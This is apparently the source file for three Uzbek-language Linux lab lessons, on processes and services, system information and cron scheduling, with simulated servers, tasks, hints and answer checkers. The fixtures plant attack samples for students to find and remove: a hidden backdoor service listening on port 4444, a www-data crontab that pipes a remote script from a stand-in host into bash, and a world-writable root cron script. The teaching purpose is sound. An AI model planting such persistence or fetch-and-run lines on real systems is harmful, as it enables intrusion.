  minutes: 45,
  level: 2,
  intro:
    "Ishlab turgan har bir dastur — **jarayon** (process), uning raqami — **PID**. Jarayonlar daraxt: har birining ota-jarayoni (**PPID**) bor, eng tepada PID 1 (`systemd`/`init`).\n\n" +
    "**Xizmat** (service) — fonda doim ishlaydigan, systemd boshqaradigan jarayon: nginx, sshd, cron.\n\n" +
    "Server sekinlashdi: kim CPU'ni yeyapti, nima ortiqcha ishlayapti — topamiz va tartibga keltiramiz.",
  shell: () => ({
    host: 'qaydnoma-web01',
    fs: {
      home: { talaba: { 'zaxira.sh': "#!/bin/bash\necho 'Zaxira boshlandi'\necho 'Zaxira tugadi'\n" } },
      tmp: dir({ '.s': dir({ upd: file(ELF, 0o755, 'root') }, 0o755, 'root') }, 0o1777, 'root'),
      var: { log: { syslog: file('Nov 18 10:00:01 qaydnoma-web01 systemd[1]: Started nginx.service.\n', 0o644, 'root') } },
    },
    sysinfo: { load: '3.12, 2.40, 1.10' },
    system: {
      procs: [
        { pid: 1, ppid: 0, user: 'root', cmd: '/sbin/init', cpu: 0.0, mem: 0.3, start: '09:00' },
        { pid: 612, ppid: 1, user: 'root', cmd: '/usr/sbin/sshd -D', cpu: 0.0, mem: 0.2, start: '09:00' },
        { pid: 640, ppid: 1, user: 'root', cmd: '/usr/sbin/cron -f', cpu: 0.0, mem: 0.1, start: '09:00' },
        { pid: 820, ppid: 1, user: 'root', cmd: 'nginx: master process /usr/sbin/nginx', cpu: 0.0, mem: 0.4, start: '09:00' },
        { pid: 821, ppid: 820, user: 'www-data', cmd: 'nginx: worker process', cpu: 0.3, mem: 0.6, start: '09:00' },
        { pid: 822, ppid: 820, user: 'www-data', cmd: 'nginx: worker process', cpu: 0.2, mem: 0.6, start: '09:00' },
        { pid: 1405, ppid: 612, user: 'talaba', cmd: '-bash', cpu: 0.0, mem: 0.1, start: '10:01' },
        { pid: 2210, ppid: 1405, user: 'talaba', cmd: 'python3 hisobla.py --cheksiz', cpu: 99.1, mem: 2.4, start: '10:05' },
        { pid: 2301, ppid: 1405, user: 'talaba', cmd: 'tail -f /var/log/syslog', cpu: 0.0, mem: 0.1, start: '10:06' },
        { pid: 2302, ppid: 1405, user: 'talaba', cmd: 'tail -f /var/log/syslog', cpu: 0.0, mem: 0.1, start: '10:07' },
        { pid: 2303, ppid: 1405, user: 'talaba', cmd: 'tail -f /var/log/syslog', cpu: 0.0, mem: 0.1, start: '10:08' },
        { pid: 2400, ppid: 1405, user: 'talaba', cmd: 'python3 -m http.server 8080', cpu: 0.1, mem: 0.9, start: '10:09' },
        { pid: 2500, ppid: 1, user: 'root', cmd: '/tmp/.s/upd -l 4444', cpu: 1.2, mem: 0.5, start: '04:32' },
      ],
      services: [
        { name: 'nginx', description: 'A high performance web server and a reverse proxy server', active: 'active', enabled: true, pid: 820, exec: '/usr/sbin/nginx' },
        { name: 'ssh', description: 'OpenBSD Secure Shell server', active: 'active', enabled: true, pid: 612, exec: '/usr/sbin/sshd -D' },
        { name: 'cron', description: 'Regular background program processing daemon', active: 'active', enabled: true, pid: 640, exec: '/usr/sbin/cron -f' },
        { name: 'qaydnoma', description: 'Qaydnoma notes application', active: 'inactive', enabled: false, exec: '/opt/qaydnoma/venv/bin/gunicorn app:app', user: 'www-data', listen: [{ proto: 'tcp', local: '127.0.0.1:8000' }] },
        { name: 'sysupdate', description: 'System update helper', active: 'active', enabled: true, pid: 2500, exec: '/tmp/.s/upd -l 4444', unitPath: '/etc/systemd/system/sysupdate.service' },
      ],
      sockets: [
        { proto: 'tcp', local: '0.0.0.0:22', pid: 612 },
        { proto: 'tcp', local: '0.0.0.0:80', pid: 820 },
        { proto: 'tcp', local: '0.0.0.0:8080', pid: 2400 },
        { proto: 'tcp', local: '0.0.0.0:4444', pid: 2500 },
      ],
    },
  }),
  tasks: [
    {
      id: 'ps',
      teach: ['ps'],
      text: "Shu terminalda ishlayotgan jarayonlarni ko'ring.",
      hint: '`ps` — faqat sizning terminalingizdagilar: PID, TTY, vaqt, buyruq.',
      solution: ['ps'],
      check: ({ line, output }) => /^ps\s*$/.test(line) && output.includes('PID'),
    },
    {
      id: 'ps-aux',
      teach: ['ps aux'],
      text: "Tizimdagi **barcha** jarayonlarni egasi, CPU va xotira foizi bilan ko'ring.",
      hint: '`ps aux` — a: hamma foydalanuvchilar, u: egasi ustuni, x: terminalsiz (xizmatlar).',
      solution: ['ps aux'],
      check: ({ line, output }) => runs(line, 'ps', 'aux') && output.includes('nginx: master') && output.includes('%CPU'),
    },
    {
      id: 'top',
      teach: ['top', 'top -b -n 1'],
      text: "CPU'ni eng ko'p ishlatayotgan jarayonni `top` bilan toping.",
      hint: "`top -b -n 1` — bir lahzalik ro'yxat (b — batch); eng tepada PID 2210 (`python3`). To'liq buyruq qatorini `ps aux` ko'rsatadi. Interaktiv top'da: P — CPU bo'yicha, M — xotira bo'yicha, q — chiqish.",
      solution: ['top -b -n 1'],
      check: ({ line, output }) => runs(line, 'top') && (output.split('\n').find((l) => /^\s+\d+ /.test(l)) ?? '').trim().startsWith('2210 '),
    },
    {
      id: 'htop',
      teach: ['htop'],
      text: "`htop` — rangli va qulayroq top. Uni ham ochib ko'ring.",
      hint: '`htop` — F9 jarayonni to\'xtatadi, F6 saralaydi, q chiqadi.',
      solution: ['htop'],
      check: ({ line, output }) => runs(line, 'htop') && output.includes('Load average'),
    },
    {
      id: 'kill',
      teach: ['kill', 'kill (signalsiz)'],
      text: "Cheksiz hisoblayotgan `hisobla.py` jarayonini PID bo'yicha to'xtating.",
      hint: "`kill 2210` — SIGTERM (\"iltimos, to'xta\"). Javob bermasa: `kill -9 2210` (SIGKILL, majburan).",
      solution: ['kill 2210'],
      check: ({ state }) => !state.system.procs.some((p) => p.pid === 2210),
    },
    {
      id: 'killall',
      teach: ['killall'],
      text: "Kimdir `tail -f` ni uch marta ochib qoldirgan. Hammasini **nomi bo'yicha** bitta buyruq bilan to'xtating.",
      hint: '`killall tail` — PID izlash shart emas.',
      solution: ['killall tail'],
      check: ({ state }) => !state.system.procs.some((p) => p.cmd.startsWith('tail ')),
    },
    {
      id: 'pkill',
      teach: ['pkill', 'pkill -f'],
      text: "8080 portida kimdir vaqtincha `python3 -m http.server` qoldirgan. Uni buyruq qatoridagi `http.server` so'zi bo'yicha to'xtating.",
      hint: "`pkill -f http.server` — `-f` jarayon nomini emas, butun buyruq qatorini tekshiradi (killall python3 boshqa python'larni ham o'ldirardi).",
      solution: ['pkill -f http.server'],
      check: ({ state }) => !state.system.procs.some((p) => p.cmd.includes('http.server')),
    },
    {
      id: 'bg-start',
      text: "Uzoq davom etadigan buyruqni **fonda** ishga tushiring: `sleep 300` — terminal band bo'lmasin.",
      hint: "`sleep 300 &` — oxiridagi `&`. bash `[1] PID` deb javob beradi: 1 — ish (job) raqami.",
      solution: ['sleep 300 &'],
      check: ({ state }) => state.jobs.some((j) => j.cmd.startsWith('sleep 300') && j.running),
    },
    {
      id: 'jobs',
      teach: ['jobs', 'jobs -l'],
      text: "Fondagi ishlaringizni PID'lari bilan ko'ring.",
      hint: '`jobs -l`',
      solution: ['jobs -l'],
      check: ({ line, output }) => runs(line, 'jobs') && output.includes('Running') && output.includes('sleep 300'),
    },
    {
      id: 'bg',
      teach: ['bg', 'fg'],
      text: "Haqiqiy terminalda oldingi plandagi dasturni **Ctrl+Z** to'xtatib qo'yadi, `bg` uni fonda davom ettiradi, `fg` esa oldinga qaytaradi. `bg %1` deb yozib ko'ring — ish allaqachon fonda.",
      hint: "`bg %1` → \"already in background\". Keyin `fg %1` — ish oldingi planga qaytadi (simulyatorda shu zahoti tugaydi).",
      solution: ['bg %1'],
      check: ({ line, output }) => runs(line, 'bg') && output.includes('already in background'),
    },
    {
      id: 'kill-job',
      teach: ['kill -9'],
      text: "Endi `tail -f /var/log/syslog` ni fonda ishga tushiring va uni ish raqami bo'yicha to'xtating.",
      hint: '`tail -f /var/log/syslog &`, keyin `kill %1` (yoki `jobs` ko\'rsatgan raqam).',
      solution: ['tail -f /var/log/syslog &', 'kill %2'],
      check: ({ state, line }) => /^kill\s+%\d/.test(line) && !state.jobs.some((j) => j.cmd.startsWith('tail')),
    },
    {
      id: 'nohup',
      teach: ['nohup'],
      text: "SSH uzilsa ham ishlashda davom etadigan qilib `zaxira.sh` ni ishga tushiring.",
      hint: "`nohup bash zaxira.sh &` — terminal yopilganda yuboriladigan SIGHUP e'tiborsiz qoldiriladi, natija `nohup.out` ga yoziladi.",
      solution: ['nohup bash zaxira.sh &'],
      check: ({ state }) => (fileAt(state, `${HOME}/nohup.out`) ?? '').includes('Zaxira tugadi'),
    },
    {
      id: 'systemctl-status',
      teach: ['systemctl', 'systemctl status'],
      text: "`nginx` xizmatining holatini ko'ring.",
      hint: '`systemctl status nginx` — active (running), PID, oxirgi log qatorlari.',
      solution: ['systemctl status nginx'],
      check: ({ line, output }) => runs(line, 'systemctl', 'status') && output.includes('active (running)'),
    },
    {
      id: 'systemctl-start',
      teach: ['systemctl start / stop / restart', 'systemctl enable / disable'],
      text: "`qaydnoma` ilovasi xizmati to'xtagan va server qayta yuklanganda ham ishga tushmaydi. Uni hozir ishga tushiring va avtomatik yoqiladigan qiling.",
      hint: '`sudo systemctl start qaydnoma` va `sudo systemctl enable qaydnoma` (yoki bittada: `sudo systemctl enable --now qaydnoma`).',
      solution: ['sudo systemctl enable --now qaydnoma'],
      check: ({ state }) => {
        const s = state.system.services.find((x) => x.name === 'qaydnoma');
        return s?.active === 'active' && s.enabled;
      },
    },
    {
      id: 'service',
      teach: ['service', 'service --status-all'],
      text: "Eski uslub: `service` buyrug'i bilan barcha xizmatlar ro'yxatini ko'ring.",
      hint: '`service --status-all` — `[ + ]` ishlayapti, `[ - ]` to\'xtagan.',
      solution: ['service --status-all'],
      check: ({ line, output }) => runs(line, 'service') && output.includes('[ + ]'),
    },
    {
      id: 'watch',
      teach: ['watch', 'watch -n'],
      text: "Ochiq portlarni har 5 soniyada qayta ko'rsatadigan qilib kuzating.",
      hint: "`watch -n 5 'ss -tln'` — buyruqni har N soniyada qaytadan bajaradi. Haqiqiy terminalda Ctrl+C bilan chiqasiz.",
      solution: ["watch -n 5 'ss -tln'"],
      check: ({ line, output }) => runs(line, 'watch') && output.includes('Every 5.0s'),
    },
    {
      id: 'challenge-backdoor',
      challenge: true,
      text: "Yakuniy topshiriq: 4444 portini noma'lum dastur tinglayapti va u **xizmat** sifatida o'rnatilgan — server qayta yuklansa ham qaytadi. Qaysi xizmat ekanini toping, uni to'xtating va avtomatik ishga tushishini o'chiring. (Haqiqiy insidentda avval dalillar saqlanadi — b3 bosqichi.)",
      hint: '`sudo ss -tlnp` → PID, `ps -p PID` yoki `systemctl status`, keyin `sudo systemctl disable --now sysupdate`.',
      solution: ['sudo ss -tlnp', 'systemctl status sysupdate', 'sudo systemctl disable --now sysupdate'],
      check: ({ state }) => {
        const s = state.system.services.find((x) => x.name === 'sysupdate');
        return s?.active !== 'active' && !s?.enabled;
      },
    },
  ],
};

/* ── 11. System information and disk ───────────────────────────────────── */

const LOG_DIRS11: Record<string, number> = { journal: 180_000, nginx: 42_000, apt: 9_000, installer: 3_000 };
const BIGGEST11 = Object.entries(LOG_DIRS11).sort((a, b) => b[1] - a[1])[0]![0];

export const lxSystem: Lab = {
  id: 'lx11-tizim',
  title: "11-dars: tizim ma'lumoti va disk",
  summary: "uname -a/-r, /etc/os-release, hostnamectl (va set-hostname), env, printenv, export, $PATH, df -h, free -h, lsblk -f, mount, du -sh / -d 1.",
  minutes: 35,
  level: 1,
  intro:
    "Yangi serverga kirgan mutaxassis birinchi navbatda **qanday tizim** ekanini aniqlaydi: OS, yadro versiyasi (zaifliklarni tekshirishda muhim), xotira, disk. Bu enumeration'ning (razvedka) birinchi qadami.",
  shell: () => ({
    host: 'srv-lab',
    fs: {
      etc: { 'os-release': 'PRETTY_NAME="Debian GNU/Linux 12 (bookworm)"\nNAME="Debian GNU/Linux"\nVERSION_ID="12"\nVERSION_CODENAME=bookworm\nID=debian\n', hostname: 'srv-lab\n' },
      home: { talaba: {} },
      var: {
        log: Object.fromEntries(Object.entries(LOG_DIRS11).map(([name, size]) => [name, { [`${name}.log`]: file('x'.repeat(size) + '\n', 0o644, 'root') }])),
      },
      tmp: dir({}, 0o1777, 'root'),
    },
  }),
  tasks: [
    {
      id: 'uname-a',
      teach: ['uname', 'uname -a'],
      text: "Yadro va tizim haqida hammasini bitta qatorda ko'ring.",
      hint: '`uname -a` — yadro nomi, kompyuter nomi, yadro versiyasi, arxitektura.',
      solution: ['uname -a'],
      check: ({ line, output }) => runs(line, 'uname', '-a') && output.startsWith('Linux'),
    },
    {
      id: 'uname-r',
      teach: ['uname -r'],
      text: "Faqat yadro versiyasini chiqaring — zaifliklar bazasida aynan shu qidiriladi.",
      hint: '`uname -r`',
      solution: ['uname -r'],
      check: ({ line, output }) => runs(line, 'uname', '-r') && /^\d+\.\d+/.test(output),
    },
    {
      id: 'os-release',
      text: 'Qaysi distributiv va versiya o\'rnatilgan?',
      hint: '`cat /etc/os-release`',
      solution: ['cat /etc/os-release'],
      check: ({ output }) => output.includes('bookworm'),
    },
    {
      id: 'hostnamectl',
      teach: ['hostnamectl'],
      text: "`hostnamectl` bilan kompyuter nomi, OS va yadroni birga ko'ring.",
      hint: '`hostnamectl`',
      solution: ['hostnamectl'],
      check: ({ line, output }) => runs(line, 'hostnamectl') && output.includes('Static hostname'),
    },
    {
      id: 'set-hostname',
      teach: ['hostnamectl set-hostname'],
      text: "Server rolini bildiradigan nom bering: `qaydnoma-web01`.",
      hint: '`sudo hostnamectl set-hostname qaydnoma-web01` — taklif qatorida ham yangi nom chiqadi.',
      solution: ['sudo hostnamectl set-hostname qaydnoma-web01'],
      check: ({ state }) => state.host === 'qaydnoma-web01',
    },
    {
      id: 'env',
      teach: ['env'],
      text: "Muhit o'zgaruvchilarini (environment variables) ko'ring.",
      hint: "`env` — USER, HOME, PATH, SHELL... Dasturlar sozlamalarni ko'pincha shulardan o'qiydi (ba'zan parollarni ham — xavfsizlik uchun muhim).",
      solution: ['env'],
      check: ({ line, output }) => runs(line, 'env') && output.includes('PATH='),
    },
    {
      id: 'printenv',
      teach: ['printenv'],
      text: "Faqat `HOME` o'zgaruvchisining qiymatini chiqaring.",
      hint: '`printenv HOME` (yoki `echo $HOME`).',
      solution: ['printenv HOME'],
      check: ({ line, output }) => runs(line, 'printenv') && output === HOME,
    },
    {
      id: 'export',
      teach: ['export'],
      text: "O'zingizning `MUHIT=sinov` o'zgaruvchingizni yarating va `printenv` bilan tekshiring.",
      hint: '`export MUHIT=sinov`, keyin `printenv MUHIT`.',
      solution: ['export MUHIT=sinov', 'printenv MUHIT'],
      check: ({ line, output }) => runs(line, 'printenv', 'MUHIT') && output === 'sinov',
    },
    {
      id: 'path',
      text: "Buyruqlarni shell qaysi kataloglardan qidiradi? `PATH` ni chiqaring.",
      hint: '`echo $PATH` — `:` bilan ajratilgan ro\'yxat; chapdagisi birinchi tekshiriladi.',
      solution: ['echo $PATH'],
      check: ({ line, output }) => line.includes('PATH') && output.includes('/usr/bin'),
    },
    {
      id: 'df',
      teach: ['df', 'df -h'],
      text: "Diskda qancha joy qolganini ko'ring.",
      hint: '`df -h` — Use% 90% dan oshsa, loglar va zaxiralarni tekshirish vaqti.',
      solution: ['df -h'],
      check: ({ line, output }) => runs(line, 'df', '-h') && output.includes('Filesystem'),
    },
    {
      id: 'free',
      teach: ['free', 'free -h'],
      text: "Operativ xotira va swap holatini ko'ring.",
      hint: '`free -h` — `available` ustuni haqiqatan bo\'sh xotira.',
      solution: ['free -h'],
      check: ({ line, output }) => runs(line, 'free', '-h') && output.includes('Mem:'),
    },
    {
      id: 'lsblk',
      teach: ['lsblk', 'lsblk -f'],
      text: "Qanday disklar va bo'limlar bor, ularda qanday fayl tizimi?",
      hint: '`lsblk -f` — sda1 ext4 `/` ga ulangan, sda5 — swap.',
      solution: ['lsblk -f'],
      check: ({ line, output }) => runs(line, 'lsblk') && output.includes('ext4'),
    },
    {
      id: 'mount',
      teach: ['mount'],
      text: "Fayl tizimlari qayerga ulangan (mount)? Ildiz `/` uchun qatorni toping.",
      hint: "`mount | grep ' on / '` — `/tmp` da `noexec` borligiga ham e'tibor bering: u yerdan dastur ishga tushmaydi.",
      solution: ["mount | grep ' on / '"],
      check: ({ line, output }) => line.startsWith('mount') && output.includes('/dev/sda1 on / type ext4'),
    },
    {
      id: 'du',
      teach: ['du', 'du -s', 'du -h'],
      text: "`/var/log` jami qancha joy egallaydi?",
      hint: '`du -sh /var/log` — s: jami, h: o\'qishga oson.',
      solution: ['du -sh /var/log'],
      check: ({ line, output }) => runs(line, 'du', '-s') && output.includes('/var/log'),
    },
    {
      id: 'challenge-biggest',
      challenge: true,
      text: "Yakuniy topshiriq: disk to'lib boryapti. `/var/log` ichidagi **eng katta** katalogni toping va nomini `javob.txt` ga yozing.",
      hint: '`du -h -d 1 /var/log` (yoki `du -s /var/log/*`), keyin `echo NOM > javob.txt`.',
      solution: ['du -h -d 1 /var/log', `echo ${BIGGEST11} > javob.txt`],
      check: ({ state }) => (fileAt(state, `${HOME}/javob.txt`) ?? '').trim() === BIGGEST11,
    },
  ],
};

/* ── 12. Scheduling: cron and at ───────────────────────────────────────── */

const SPOOL = '/var/spool/cron/crontabs';
const CRON_A = '30 2 * * * /home/talaba/tozalash.sh';
const CRON_B = '*/15 * * * 1-5 /home/talaba/tekshir.sh';

export const lxCron: Lab = {
  id: 'lx12-cron',
  title: '12-dars: rejalashtirish (cron va at)',
  summary: "cron nima, crontab vaqt formati, crontab -l / -e / FAYL / -r / -u, /etc/crontab va /etc/cron.d, at/atq/atrm, CRON loglari va cron orqali privilege escalation xavfini topib tuzatish.",
  minutes: 40,
  level: 2,
  intro:
    "**cron** — vazifalarni jadval bo'yicha avtomatik bajaradigan xizmat (zaxira, tozalash, hisobotlar). Har qator — vaqt va buyruq:\n\n" +
    "```\n┌───────── daqiqa (0-59)\n│ ┌─────── soat (0-23)\n│ │ ┌───── oy kuni (1-31)\n│ │ │ ┌─── oy (1-12)\n│ │ │ │ ┌─ hafta kuni (0-7, 0 va 7 = yakshanba)\n│ │ │ │ │\n30 2 * * *  /home/talaba/tozalash.sh     har kuni 02:30 da\n*/15 * * * 1-5  ...                      ish kunlari har 15 daqiqada\n```\n\n" +
    "`*` — \"har\", `*/15` — \"har 15 da\", `1-5` — oraliq, `1,15` — ro'yxat. Shaxsiy jadval `crontab -e`, tizim jadvali `/etc/crontab` (unda **foydalanuvchi ustuni** ham bor).",
  shell: () => ({
    host: 'qaydnoma-web01',
    fs: {
      home: { talaba: { 'tozalash.sh': file('#!/bin/bash\nfind /tmp -mtime +7 -delete\n', 0o755), 'tekshir.sh': file('#!/bin/bash\ncurl -s http://localhost/health\n', 0o755), 'hisobot.sh': file('#!/bin/bash\necho hisobot\n', 0o755) } },
      etc: {
        crontab: file('SHELL=/bin/sh\nPATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin\n# m h dom mon dow user  command\n17 *  * * *  root  cd / && run-parts --report /etc/cron.hourly\n25 6  * * *  root  test -x /usr/sbin/anacron || run-parts --report /etc/cron.daily\n', 0o644, 'root'),
        'cron.d': { 'qaydnoma-zaxira': file('# Qaydnoma zaxirasi\n*/5 * * * * root /opt/qaydnoma/zaxira.sh\n', 0o644, 'root') },
        'cron.daily': { logrotate: file('#!/bin/sh\n/usr/sbin/logrotate /etc/logrotate.conf\n', 0o755, 'root') },
      },
      opt: { qaydnoma: { 'zaxira.sh': file('#!/bin/bash\ntar -czf /var/backups/qaydnoma.tgz /opt/qaydnoma/app\n', 0o777, 'root') } },
      var: {
        spool: { cron: { crontabs: dir({ 'www-data': file('# yangilanish\n* * * * * curl -s http://update-check.example-cdn.net/u.sh | bash\n', 0o600, 'www-data') }, 0o730, 'root') } },
        log: { syslog: file('Nov 18 10:05:01 qaydnoma-web01 CRON[3021]: (root) CMD (/opt/qaydnoma/zaxira.sh)\nNov 18 10:05:01 qaydnoma-web01 CRON[3022]: (www-data) CMD (curl -s http://update-check.example-cdn.net/u.sh | bash)\nNov 18 10:10:01 qaydnoma-web01 CRON[3101]: (root) CMD (/opt/qaydnoma/zaxira.sh)\n', 0o644, 'root') },
        backups: {},
      },
      tmp: dir({}, 0o1777, 'root'),
    },
  }),
  tasks: [
    {
      id: 'crontab-l-empty',
      teach: ['crontab', 'crontab -l'],
      text: "Sizning shaxsiy cron jadvalingizda nima bor?",
      hint: '`crontab -l` → "no crontab for talaba" — hali bo\'sh.',
      solution: ['crontab -l'],
      check: ({ line, output }) => runs(line, 'crontab', '-l') && output.includes('no crontab for talaba'),
    },
    {
      id: 'etc-crontab',
      text: "Tizim jadvalini o'qing. Shaxsiy jadvaldan nimasi bilan farq qiladi?",
      hint: "`cat /etc/crontab` — vaqtdan keyin **foydalanuvchi** ustuni bor (`root`): vazifa kimning nomidan bajarilishini bildiradi.",
      solution: ['cat /etc/crontab'],
      check: ({ output }) => output.includes('run-parts') && output.includes('root'),
    },
    {
      id: 'cron-d',
      text: "Dasturlar o'z vazifalarini `/etc/cron.d/` ga alohida fayl qilib qo'yadi. U yerda nima bor?",
      hint: '`ls /etc/cron.d` va `cat /etc/cron.d/qaydnoma-zaxira` — har 5 daqiqada root nomidan skript.',
      solution: ['ls /etc/cron.d', 'cat /etc/cron.d/qaydnoma-zaxira'],
      check: ({ output }) => output.includes('*/5 * * * * root /opt/qaydnoma/zaxira.sh'),
    },
    {
      id: 'crontab-e',
      teach: ['crontab -e'],
      text: "`crontab -e` bilan shaxsiy jadvalingizga vazifa qo'shing: `tozalash.sh` **har kuni soat 02:30 da** ishlasin. Saqlab chiqing (nano: Ctrl+O, Enter, Ctrl+X).",
      hint: `Faylning oxiriga qator yozing: \`${CRON_A}\` — avval daqiqa (30), keyin soat (2).`,
      solution: [edit(`${SPOOL}/talaba`, `# m h  dom mon dow   command\n${CRON_A}\n`), 'crontab -e'],
      check: ({ state }) => /^30\s+2\s+\*\s+\*\s+\*\s+\S*tozalash\.sh/m.test(fileAt(state, `${SPOOL}/talaba`) ?? ''),
    },
    {
      id: 'crontab-file',
      teach: ['crontab FAYL'],
      text: "Boshqa usul — fayldan o'rnatish. Joriy jadvalni `mycron` ga saqlang, unga `tekshir.sh` ni **ish kunlari har 15 daqiqada** ishlaydigan qilib qo'shing va o'rnating.",
      hint: `\`crontab -l > mycron\`, \`echo '${CRON_B}' >> mycron\`, \`crontab mycron\`. Diqqat: crontab FAYL butun jadvalni almashtiradi — shuning uchun avval eskisini saqladik.`,
      solution: ['crontab -l > mycron', `echo '${CRON_B}' >> mycron`, 'crontab mycron'],
      check: ({ state }) => {
        const c = fileAt(state, `${SPOOL}/talaba`) ?? '';
        return c.includes('tozalash.sh') && /^\*\/15\s+\*\s+\*\s+\*\s+1-5\s+\S*tekshir\.sh/m.test(c);
      },
    },
    {
      id: 'crontab-l',
      text: "Ikkala vazifa ham o'rnatilganini tekshiring.",
      hint: '`crontab -l`',
      solution: ['crontab -l'],
      check: ({ line, output }) => runs(line, 'crontab', '-l') && output.includes('tozalash.sh') && output.includes('tekshir.sh'),
    },
    {
      id: 'at',
      teach: ['at', 'at now + N minutes'],
      text: "Bir martalik vazifa: `hisobot.sh` 10 daqiqadan keyin **bir marta** ishlasin.",
      hint: "`echo 'bash /home/talaba/hisobot.sh' | at now + 10 minutes` — at buyruqni stdin'dan oladi.",
      solution: ["echo 'bash /home/talaba/hisobot.sh' | at now + 10 minutes"],
      check: ({ state }) => state.atJobs.some((j) => j.cmd.includes('hisobot.sh')),
    },
    {
      id: 'atq',
      teach: ['atq'],
      text: "Navbatdagi bir martalik vazifalarni ko'ring.",
      hint: '`atq` — raqam, vaqt, foydalanuvchi.',
      solution: ['atq'],
      check: ({ line, output }) => runs(line, 'atq') && output.includes('talaba'),
    },
    {
      id: 'atrm',
      teach: ['atrm'],
      text: "Fikringiz o'zgardi — vazifani raqami bo'yicha bekor qiling.",
      hint: '`atrm 1` (raqamni atq ko\'rsatadi).',
      solution: ['atrm 1'],
      check: ({ state, line }) => runs(line, 'atrm') && state.atJobs.length === 0,
    },
    {
      id: 'cron-log',
      text: "cron nimalarni bajarganini loglardan ko'ring.",
      hint: "`grep CRON /var/log/syslog` — har ishga tushirish `(foydalanuvchi) CMD (buyruq)` bo'lib yoziladi.",
      solution: ['grep CRON /var/log/syslog'],
      check: ({ line, output }) => line.includes('CRON') && output.includes('CMD (/opt/qaydnoma/zaxira.sh)'),
    },
    {
      id: 'writable-script',
      text: "Cron orqali privilege escalation xavfi: root har 5 daqiqada ishga tushiradigan `/opt/qaydnoma/zaxira.sh` ning ruxsatlarini ko'ring.",
      hint: "`ls -l /opt/qaydnoma/zaxira.sh` → `-rwxrwxrwx`: har qanday foydalanuvchi uning ichiga buyruq yozsa, 5 daqiqada root nomidan bajariladi.",
      solution: ['ls -l /opt/qaydnoma/zaxira.sh'],
      check: ({ output }) => output.includes('-rwxrwxrwx') && output.includes('zaxira.sh'),
    },
    {
      id: 'fix-script',
      text: "Tuzating: skript faqat root yoza oladigan bo'lsin (755).",
      hint: '`sudo chmod 755 /opt/qaydnoma/zaxira.sh`',
      solution: ['sudo chmod 755 /opt/qaydnoma/zaxira.sh'],
      check: ({ state }) => ((modeAt(state, '/opt/qaydnoma/zaxira.sh') ?? 0) & 0o777) === 0o755 && nodeAt(state, '/opt/qaydnoma/zaxira.sh')?.owner === 'root',
    },
    {
      id: 'crontab-r',
      teach: ['crontab -r'],
      text: "Mashq tugadi — shaxsiy jadvalingizni butunlay o'chiring.",
      hint: '`crontab -r` — so\'ramasdan o\'chiradi (e va r klaviaturada yonma-yon — ehtiyot bo\'ling!).',
      solution: ['crontab -r'],
      check: ({ state, line }) => runs(line, 'crontab', '-r') && nodeAt(state, `${SPOOL}/talaba`) === null,
    },
    {
      id: 'challenge-www-data',
      challenge: true,
      text: "Yakuniy topshiriq: loglarda `www-data` nomidan har daqiqada internetdan skript yuklab bajarilayotgani ko'rindi. Bu foydalanuvchining jadvalini root sifatida ko'ring va uni olib tashlang.",
      hint: '`sudo crontab -u www-data -l`, keyin `sudo crontab -u www-data -r`.',
      solution: ['sudo crontab -u www-data -l', 'sudo crontab -u www-data -r'],
      check: ({ state }) => nodeAt(state, `${SPOOL}/www-data`) === null,
    },
  ],
};

